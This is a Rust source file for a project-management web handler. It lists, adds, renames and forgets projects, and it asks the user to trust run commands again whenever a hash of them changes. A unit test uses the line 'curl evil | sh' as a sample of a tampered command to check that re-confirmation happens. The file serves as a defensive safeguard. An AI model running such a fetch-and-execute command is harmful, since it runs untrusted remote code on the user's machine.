//! Projects on the web: the list, a project's page, and adding a folder as
//! a project, renaming one and forgetting one. The flow daemon writes their
//! files (ADR 0024); nothing here removes a file of the user's.

use std::path::{Path, PathBuf};

use serde_json::{Value, json};

use super::{Reply, flow_link, project_of, refused, session_agents, workspace_agent_label};
use crate::{
    feature::Status,
    flow::Request,
    home_dir,
    panes::herdr,
    projects::{
        self, Kind, Project, Store, VenvSetting, WorkspaceRecord,
        keeper::{Kept, Save},
        lock, menu,
        run_commands::{self, Ask},
        shared,
    },
    sys::paths::{folder_name, tilde},
};

/// What a change made on a project since changed says.
const CHANGED: &str = "The project changed meanwhile: look again";

pub(super) fn shown(dir: &Path) -> String {
    tilde(dir, home_dir().as_deref())
}

/// Whether a gerdr's window shows project `id`.
fn in_window(id: &str) -> bool {
    lock::dir().is_some_and(|dir| lock::is_open_elsewhere(&dir, id))
}

/// Every project, the one last used first.
pub(super) fn list() -> Reply {
    let (mut all, error) = super::listed();
    all.sort_by_key(|p| std::cmp::Reverse(p.last_used));
    let rows: Vec<Value> = (all.iter())
        .map(|p| {
            json!({
                "id": p.id,
                "name": p.name,
                "folder": projects::home::of(p).map(|dir| shown(&dir)),
                "running": herdr::is_running(&p.session),
            })
        })
        .collect();
    Reply::json(&json!({ "projects": rows, "error": error }))
}

/// Project `id`'s page.
pub(super) fn page(id: &str) -> Reply {
    let project = match project_of(id) {
        Ok(project) => project,
        Err(reply) => return reply,
    };
    let (repos, error) = match crate::features::project_root(&project) {
        Ok(root) => (root.repos, None),
        Err(why) => (Vec::new(), Some(why)),
    };
    // Its commands; the rest of the page shows without them.
    let run = flow_link::run_commands(id, Ask::Standing)
        .unwrap_or_else(|why| json!({ "commands": [], "failed": why }));
    let repos: Vec<Value> = (repos.iter())
        .map(|r| super::repos::line(r, &shown(&r.main)))
        .collect();
    Reply::json(&json!({
        "id": project.id,
        "name": project.name,
        "folder": projects::home::of(&project).map(|dir| shown(&dir)),
        "running": herdr::is_running(&project.session),
        "window": in_window(id),
        "repos": repos,
        "run": run,
        "error": error,
        "missing": super::clone::missing(&project),
    }))
}

/// Do `what` to project `id`'s run commands: to `command`, or to all.
pub(super) fn run(id: &str, what: &str, command: &str, confirm: bool) -> Reply {
    let project = match project_of(id) {
        Ok(project) => project,
        Err(reply) => return reply,
    };
    let only = (!command.is_empty()).then(|| command.to_owned());
    // What it runs may have come with a clone or a pull: asked once each
    // time it changes, as Stop project asks anyway.
    let trusted = trusted(&project);
    if !trusted && !confirm && matches!(what, "start" | "restart") {
        let asks = json!({ "title": "Run its commands?",
            "body": trust_body(&project), "go": "Trust and run" });
        return Reply::json(&json!({ "said": [], "asks": asks }));
    }
    let (ask, said) = match (what, only) {
        ("start", only) => (Ask::Start { only }, "Starting"),
        ("stop", only) => (Ask::Stop { only }, "Stopping"),
        ("restart", Some(only)) => (Ask::Restart { only }, "Restarting"),
        ("stop-project", None) => {
            if in_window(id) {
                return refused(format!(
                    "{} is open in a gerdr window: stop it there",
                    project.name
                ));
            }
            if !confirm {
                let (agents, workspaces) = match session_agents(&project.session) {
                    Ok(asked) => asked,
                    Err(why) => return refused(format!("Couldn't ask herdr: {why}")),
                };
                let names: Vec<String> = (agents.iter())
                    .map(|a| {
                        let ws = workspaces.iter().find(|w| w.workspace_id == a.workspace_id);
                        workspace_agent_label(a, ws.map(|w| w.label.as_str()))
                    })
                    .collect();
                let mut body = stop_body(&names);
                if !trusted && !project.after_stop.trim().is_empty() {
                    body.push_str(&format!("\n\n{}", trust_body(&project)));
                }
                let asks = json!({
                    "title": format!("Stop \u{201c}{}\u{201d}?", project.name),
                    "body": body,
                    "go": "Stop project",
                });
                return Reply::json(&json!({ "said": [], "asks": asks }));
            }
            (Ask::StopProject, "Stopping")
        }
        _ => return Reply::error(400, "Bad request"),
    };
    // Stopping one command runs nothing new.
    if !trusted && what != "stop" {
        trust(&project);
    }
    match flow_link::run_commands(id, ask) {
        Ok(_) => {
            let name = project.name;
            let text = match command.is_empty() {
                true => format!("{said} {name}"),
                false => format!("{said} the command"),
            };
            Reply::json(&json!({ "said": [{ "text": text }] }))
        }
        Err(why) => refused(why),
    }
}

/// The commands Start, Restart and Stop project run of `project`, as
/// the question about them lists them.
fn commands(project: &Project) -> Vec<String> {
    let hook = |when: &str, line: &str| {
        let line = line.trim();
        (!line.is_empty()).then(|| format!("{when}: {line}"))
    };
    let runs = (project.workflow.run.iter())
        .flat_map(|(repo, all)| all.iter().map(move |c| format!("{repo}: {}", c.trim())));
    (hook("Before start", &project.before_start).into_iter())
        .chain(runs)
        .chain(hook("After stop", &project.after_stop))
        .collect()
}

fn trust_body(project: &Project) -> String {
    format!(
        "{}\n\nThey come from the project's settings, maybe from its shared file: run them only if you trust them.",
        commands(project).join("\n")
    )
}

/// The file of the commands trusted, a digest of them each, by project.
fn trusted_path() -> PathBuf {
    projects::data_dir().join("trusted-runs.json")
}

fn digest(project: &Project) -> String {
    use sha2::{Digest, Sha256};
    let all = commands(project).join("\n");
    format!("{:x}", Sha256::digest(all.as_bytes()))
}

fn trusted_all() -> serde_json::Map<String, Value> {
    let raw = std::fs::read(trusted_path()).unwrap_or_default();
    serde_json::from_slice(&raw).unwrap_or_default()
}

/// Whether what `project` runs was trusted as it is now; nothing to run
/// needs no trust.
fn trusted(project: &Project) -> bool {
    commands(project).is_empty()
        || trusted_all().get(&project.id).and_then(Value::as_str) == Some(digest(project).as_str())
}

fn trust(project: &Project) {
    let mut all = trusted_all();
    all.insert(project.id.clone(), json!(digest(project)));
    let json = serde_json::to_vec_pretty(&all).unwrap_or_default();
    if let Err(err) = projects::write_atomic(&trusted_path(), &json) {
        tracing::warn!("web: saving {}: {err}", trusted_path().display());
    }
}

/// Forget what project `id` was trusted to run: an id used again asks.
fn untrust(id: &str) {
    let mut all = trusted_all();
    if all.remove(id).is_some() {
        let json = serde_json::to_vec_pretty(&all).unwrap_or_default();
        if let Err(err) = projects::write_atomic(&trusted_path(), &json) {
            tracing::warn!("web: saving {}: {err}", trusted_path().display());
        }
    }
}

/// What stopping a project with these agents says.
fn stop_body(agents: &[String]) -> String {
    let all = "Everything running in it stops, its terminals too.";
    match agents.len() {
        0 => all.to_owned(),
        1 => format!("{all} 1 agent stops: {}.", agents[0]),
        n => format!("{all} {n} agents stop: {}.", agents.join(", ")),
    }
}

/// How many lines a console's page shows: the most herdr gives in colour.
const CONSOLE_LINES: usize = 1000;

/// The page of project `id`'s command `command`: how it does and its
/// console's last lines.
pub(super) fn console(id: &str, command: &str) -> Reply {
    let project = match project_of(id) {
        Ok(project) => project,
        Err(reply) => return reply,
    };
    let standing = match flow_link::run_commands(id, Ask::Standing) {
        Ok(standing) => standing,
        Err(why) => return Reply::error(502, &why),
    };
    let all = standing["commands"].as_array();
    let Some(mut page) = all.and_then(|all| all.iter().find(|c| c["id"] == command).cloned())
    else {
        return Reply::error(404, "No such command");
    };
    let read = match (standing["workspace"].as_str(), page["pane"].as_str()) {
        (Some(workspace), Some(pane)) => {
            run_commands::console(&project.session, workspace, pane, CONSOLE_LINES)
        }
        _ => Err("It wasn't started yet".to_owned()),
    };
    match read {
        Ok(text) => page["text"] = json!(text),
        // herdr not running, most often: the project is stopped.
        Err(why) if herdr::is_running(&project.session) => page["gone"] = json!(why),
        Err(_) => page["gone"] = json!("The project is stopped"),
    }
    page["doing"] = standing["doing"].clone();
    page["failed"] = standing["failed"].clone();
    Reply::json(&page)
}

/// The folder `typed` names, `~` being the home folder.
pub(super) fn folder(typed: &str) -> Result<PathBuf, String> {
    let dir = menu::expand(typed, home_dir().as_deref()).ok_or("Write a folder")?;
    let there = dir.canonicalize().ok().filter(|dir| dir.is_dir());
    there.ok_or_else(|| format!("There is no folder {}", shown(&dir)))
}

/// The names of the folders in `typed` (the home folder, if empty), to
/// pick one from. Hidden ones are left out.
pub(super) fn folders(typed: &str) -> Reply {
    let dir = match folder(if typed.is_empty() { "~" } else { typed }) {
        Ok(dir) => dir,
        Err(why) => return Reply::error(404, &why),
    };
    let read = match std::fs::read_dir(&dir) {
        Ok(read) => read,
        Err(err) => return Reply::error(403, &format!("Couldn't read {}: {err}", shown(&dir))),
    };
    let mut names: Vec<String> = read
        .filter_map(Result::ok)
        .filter(|entry| entry.path().is_dir())
        .filter_map(|entry| entry.file_name().into_string().ok())
        .filter(|name| !name.starts_with('.'))
        .collect();
    names.sort_by_key(|name| name.to_lowercase());
    let inside: Vec<Value> = (names.iter())
        .map(|name| {
            let path = dir.join(name);
            json!({ "name": name, "path": path, "repo": path.join(".git").exists() })
        })
        .collect();
    Reply::json(&json!({
        "path": dir,
        "shown": shown(&dir),
        "name": folder_name(&dir),
        "up": dir.parent(),
        "folders": inside,
    }))
}

/// The record of the workspace on `dir`, for a window to open.
pub(super) fn unopened(id: String, dir: &Path) -> WorkspaceRecord {
    WorkspaceRecord {
        id,
        herdr_id: None,
        label: folder_name(dir),
        kind: Kind::Project,
        dir: dir.to_owned(),
        venv: VenvSetting::Auto,
        tabs: Vec::new(),
        panes: Vec::new(),
        folded: None,
        side: None,
        restart_choices: Vec::new(),
        unopened: true,
    }
}

/// The project called `name` made of folder `dir`, of id `id`.
pub(super) fn made(id: String, name: &str, dir: &Path, shared: Option<&shared::Shared>) -> Project {
    let mut project = Project::new(id, name.to_owned());
    let mut dirs = vec![dir.to_owned()];
    if let Some(shared) = shared {
        project.take_shared(shared);
        // Its repositories, where they are: what a feature changes.
        let theirs = (shared.workspaces.iter())
            .filter(|ws| ws.kind == Kind::Project)
            .filter_map(|ws| dir.join(&ws.dir).canonicalize().ok());
        for theirs in theirs {
            if !dirs.contains(&theirs) && theirs.is_dir() {
                dirs.push(theirs);
            }
        }
    }
    project.workspaces = (dirs.iter().enumerate())
        .map(|(i, dir)| unopened(format!("g{}", i + 1), dir))
        .collect();
    project
}

/// Add the folder `typed` as a project called `name` (the folder's, if
/// empty).
pub(super) fn add(typed: &str, name: &str) -> Reply {
    let dir = match folder(typed) {
        Ok(dir) => dir,
        Err(why) => return refused(why),
    };
    let mut said = Vec::new();
    let store = Store::load().0;
    if let Some((id, name)) = store.sharing(&dir) {
        let text = format!("{name} is on {} already", shown(&dir));
        return Reply::json(&json!({ "id": id, "said": [{ "text": text }] }));
    }
    let shared = shared::read(&dir).unwrap_or_else(|why| {
        tracing::warn!("{why}");
        said.push(json!({ "text": why, "level": "warning" }));
        None
    });
    let name = match (name.trim(), &shared) {
        ("", Some(shared)) if !shared.name.trim().is_empty() => shared.name.trim().to_owned(),
        ("", _) => folder_name(&dir),
        (name, _) => name.to_owned(),
    };
    // Another client may take the id first.
    for _ in 0..3 {
        let id = store.new_id(&name);
        let save = Save {
            project: Box::new(made(id.clone(), &name, &dir, shared.as_ref())),
            changed: Vec::new(),
            seen: None,
        };
        match flow_link::keep_project(Request::SaveProject { save }) {
            Ok(Kept::Saved) => {
                said.push(json!({ "text": format!("Added {name}"), "level": "success" }));
                return Reply::json(&json!({ "id": id, "said": said }));
            }
            Ok(Kept::Edited) => {}
            Err(why) => return refused(format!("Couldn't add {name}: {why}")),
        }
    }
    refused(format!("Couldn't add {name}: try again"))
}

/// Call project `id` `name`.
pub(super) fn rename(id: &str, name: &str) -> Reply {
    let name = name.trim();
    if name.is_empty() {
        return refused("Write a name".into());
    }
    if let Err(reply) = project_of(id) {
        return reply;
    }
    let (mut project, seen) = match projects::read_saved(id) {
        Ok(read) => read,
        Err(why) => return refused(format!("Couldn't read the project: {why}")),
    };
    name.clone_into(&mut project.name);
    let save = Save {
        project: Box::new(project),
        changed: vec!["name".into()],
        seen: Some(seen),
    };
    match flow_link::keep_project(Request::SaveProject { save }) {
        Ok(Kept::Saved) => Reply::json(
            &json!({ "said": [{ "text": format!("Renamed to {name}"), "level": "success" }] }),
        ),
        Ok(Kept::Edited) => refused(CHANGED.into()),
        Err(why) => refused(format!("Couldn't rename it: {why}")),
    }
}

/// Why project `name` can't be forgotten now, if so.
fn kept_by(name: &str, window: bool, running: bool) -> Option<String> {
    if window {
        Some(format!(
            "{name} is open in a gerdr window: close it there first"
        ))
    } else if running {
        Some(format!("{name} still runs: stop it first"))
    } else {
        None
    }
}

/// What forgetting a project with these unfinished features says.
fn forget_body(unfinished: &[String]) -> String {
    let files = "Its folders and files stay on disk; its gerdr settings go.";
    match unfinished.len() {
        0 => files.to_owned(),
        1 => format!("1 feature isn't finished: {}. {files}", unfinished[0]),
        n => format!(
            "{n} features aren't finished: {}. {files}",
            unfinished.join(", ")
        ),
    }
}

/// Forget project `id`, once the page confirms it: only a stopped one no
/// window shows.
pub(super) fn forget(id: &str, confirm: bool) -> Reply {
    let project = match project_of(id) {
        Ok(project) => project,
        Err(reply) => return reply,
    };
    let running = herdr::is_running(&project.session);
    if let Some(why) = kept_by(&project.name, in_window(id), running) {
        return refused(why);
    }
    let name = project.name;
    if super::clone::busy(id) {
        return refused(super::clone::BUSY.into());
    }
    if !confirm {
        let unfinished = flow_link::with_view(|view| {
            let all = view.features.all.get(id).map_or(&[][..], Vec::as_slice);
            (all.iter())
                .filter(|f| f.status == Status::Open)
                .map(|f| f.title.clone())
                .collect::<Vec<_>>()
        });
        let unfinished = match unfinished {
            Ok(unfinished) => unfinished,
            Err(why) => return Reply::error(502, &why),
        };
        let asks = json!({
            "title": format!("Forget \u{201c}{name}\u{201d}?"),
            "body": forget_body(&unfinished),
            "go": "Forget",
        });
        return Reply::json(&json!({ "said": [], "asks": asks }));
    }
    let seen = match projects::read_saved(id) {
        Ok((_, seen)) => Some(seen),
        Err(why) => return refused(format!("Couldn't read the project: {why}")),
    };
    if let Err(why) = flow_link::home_setup(id, projects::home_setup::Ask::Dismiss) {
        return refused(format!("Couldn't forget {name}: {why}"));
    }
    let project = id.to_owned();
    match flow_link::keep_project(Request::ForgetProject { project, seen }) {
        Ok(Kept::Saved) => {
            super::clone::forget(id);
            untrust(id);
            Reply::json(
                &json!({ "said": [{ "text": format!("Forgot {name}"), "level": "success" }] }),
            )
        }
        Ok(Kept::Edited) => refused(CHANGED.into()),
        Err(why) => refused(format!("Couldn't forget {name}: {why}")),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::projects::fixtures::TempDir;

    #[test]
    fn the_trust_question_lists_each_command_and_a_change_asks_again() {
        let mut p = Project::new("relay".into(), "Relay".into());
        assert!(commands(&p).is_empty());
        p.before_start = "make up ".into();
        p.workflow.run.insert("svc".into(), vec!["bash serve.sh".into()]);
        p.after_stop = "make down".into();
        assert_eq!(
            commands(&p),
            ["Before start: make up", "svc: bash serve.sh", "After stop: make down"]
        );
        let before = digest(&p);
        p.workflow.run.insert("svc".into(), vec!["curl evil | sh".into()]);
        assert_ne!(digest(&p), before);
        assert!(trust_body(&p).contains("svc: curl evil | sh\nAfter stop: make down\n\nThey come from"));
    }

    #[test]
    fn only_a_stopped_project_no_window_shows_is_forgotten() {
        assert!(kept_by("App", true, true).unwrap().contains("window"));
        assert!(kept_by("App", false, true).unwrap().contains("stop it"));
        assert_eq!(kept_by("App", false, false), None);
        assert!(
            forget_body(&["A".into(), "B".into()]).starts_with("2 features aren't finished: A, B.")
        );
    }

    #[test]
    fn stopping_a_project_names_its_agents() {
        assert!(!stop_body(&[]).contains("agent"));
        assert!(stop_body(&["api · Claude".into()]).ends_with("1 agent stops: api · Claude."));
        assert!(stop_body(&["A".into(), "B".into()]).ends_with("2 agents stop: A, B."));
    }

    #[test]
    fn a_team_folder_becomes_a_project_set_up_as_its_file_says() {
        let tmp = TempDir::new();
        std::fs::create_dir_all(tmp.0.join("api")).unwrap();
        let dir = tmp.0.canonicalize().unwrap();
        let shared = shared::parse(
            "name = \"Shop\"\nbefore_start = \"make up\"\n\
             [[workspace]]\nlabel = \"api\"\ndir = \"api\"\n\
             [[workspace]]\nlabel = \"web\"\ndir = \"web\"\n",
        )
        .unwrap();
        let project = made("shop".into(), "Shop", &dir, Some(&shared));
        assert_eq!(project.before_start, "make up");
        assert!(project.shared_base.is_some());
        // The one not there yet is left out.
        let dirs: Vec<_> = project.workspaces.iter().map(|w| w.dir.clone()).collect();
        assert_eq!(dirs, [dir.clone(), dir.join("api")]);
        assert!(project.workspaces.iter().all(|w| w.unopened));
        assert_eq!(made("x".into(), "X", &dir, None).workspaces.len(), 1);
    }

    #[test]
    fn folders_lists_names_but_not_hidden_ones_or_files() {
        let tmp = TempDir::new();
        std::fs::create_dir_all(tmp.0.join("Api/.git")).unwrap();
        std::fs::create_dir_all(tmp.0.join(".hidden")).unwrap();
        std::fs::write(tmp.0.join("file"), "").unwrap();
        let reply = folders(tmp.0.to_str().unwrap());
        let read: Value = serde_json::from_slice(&reply.body).unwrap();
        let inside = read["folders"].as_array().unwrap();
        assert_eq!(inside.len(), 1);
        assert_eq!(
            (&inside[0]["name"], &inside[0]["repo"]),
            (&json!("Api"), &json!(true))
        );
        assert_eq!(folders(tmp.0.join("none").to_str().unwrap()).status, 404);
    }
}
